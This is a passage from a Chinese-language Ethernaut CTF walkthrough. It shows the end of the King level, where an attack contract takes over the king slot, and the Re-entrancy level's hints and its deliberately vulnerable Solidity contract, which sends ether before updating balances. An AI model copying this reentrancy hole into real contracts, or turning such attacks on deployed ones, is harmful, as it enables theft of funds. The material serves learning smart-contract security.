// '0x0c50360667EcB5dd688c2Dec7394E691c9efAf95'
```

这时候我们直接部署攻击合约（把上面合约地址填到deploy里去

![1770448986672](./images/06.webp)

再看国王就发现变了

```
await contract._king()
// '0xD6BaB814Cc488f70C7CAa8CB76b5057B37F61f5B'
```

会发现已经变成了合约地址

确认之后提交就行。

## Re-entrancy

提示：

这一关的目标是偷走合约的所有资产.

这些可能有帮助:

- 不可信的合约可以在你意料之外的地方执行代码.
- Fallback methods
- 抛出/恢复 bubbling
- 有的时候攻击一个合约的最好方式是使用另一个合约.
- 查看上方帮助页面, [“Beyond the console”](https://ethernaut.openzeppelin.com/help) 部分

合约：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.12;

import "openzeppelin-contracts-06/math/SafeMath.sol";

contract Reentrance {
    using SafeMath for uint256;

    mapping(address => uint256) public balances;

    function donate(address _to) public payable {
        balances[_to] = balances[_to].add(msg.value);
    }

    function balanceOf(address _who) public view returns (uint256 balance) {
        return balances[_who];
    }

    function withdraw(uint256 _amount) public {
        if (balances[msg.sender] >= _amount) {
            (bool result,) = msg.sender.call{value: _amount}("");
            if (result) {
                _amount;
            }
            balances[msg.sender] -= _amount;
        }
    }

    receive() external payable {}
}
```

# CTF中区块链题目

## ?CTF，本周的签到

详见[QCTF2025misc出题手记 | MetaVi](https://metaviii.github.io/2025/10/QCTF2025misc%E5%87%BA%E9%A2%98%E6%89%8B%E8%AE%B0/)

## 极客大挑战

这里是官方wp：[第十六届极客大挑战官方 Writeup - 飞书云文档](https://h0lm2pyudgf.feishu.cn/wiki/WfIrwr9FlivYtckwd66cPzCNnHd)

具体的题目的话在wp里可以看到。
